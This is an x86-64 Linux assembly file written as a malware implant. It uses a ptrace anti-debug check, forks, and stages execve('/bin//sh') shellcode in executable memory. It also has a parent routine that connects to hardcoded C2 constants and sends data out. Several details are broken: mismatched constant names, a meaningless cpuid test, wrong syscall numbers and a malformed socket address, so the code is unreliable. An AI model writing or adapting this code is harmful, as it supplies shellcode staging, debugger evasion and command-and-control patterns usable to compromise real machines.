section .text
    global _start

section .data
    C2_IP equ 0x0100007F
    C2_Port equ 0x5C11
    SHELLCODE equ 0x601000

_start:
    mov eax, 0x1
    cpuid 
    test rax, 0x80000000
    jnz exit

    mov rax, 0x65
    xor rdi, rdi
    syscall
    cmp rax, -1
    je exit

    mov rax, 0x39
    syscall
    test rax, rax
    jnz parent_process

    mov rax, 0x9
    xor rdi, rdi
    mov rsi, 0x1000
    mov rdx, 0x7
    mov r10, 0x22
    mov r8, -1
    xor r9, r9
    syscall
    mov r15, rax

    jmp short shellcode_call

shellcode_ret:
    pop rsi
    mov rcx, shellcode_end - shellcode_start
    rep movsb
    jmp r15

shellcode_call:
    call shellcode_ret

shellcode_start:
    db 0x48,0x31,0xff,0x48,0x31,0xf6,0x48,0x31,0xd2,0x48,0x31,0xc0,0x50,0x48,0xbb
    db 0x2f,0x62,0x69,0x6e,0x2f,0x2f,0x73,0x68,0x53,0x48,0x89,0xe7,0x50,0x57,0x48
    db 0x89,0xe6,0xb0,0x3b,0x0f,0x05

shellcode_end:

parent_process:
    mov rax, 0x29
    mov rdi, 0x2
    mov rsi, 0x1
    xor rdx, rdx
    syscall
    mov r14, rax

    push C2_IP
    push C2_PORT
    mov rdi, r14
    mov rsi, rsp
    mov rdx, 0x10
    mov rax, 0x2a
    syscall

    mov rax, 0x66
    sub rsp, 0x40
    mov rdi, rsp
    mov rsi, 0x40
    syscall

    mov rax, 0x1
    mov rdi, r14
    mov rsi, rsp
    mov rdx, 0x40
    syscall

exit:
    mov rax, 0x3c
    xor rdi, rdi
    syscall

    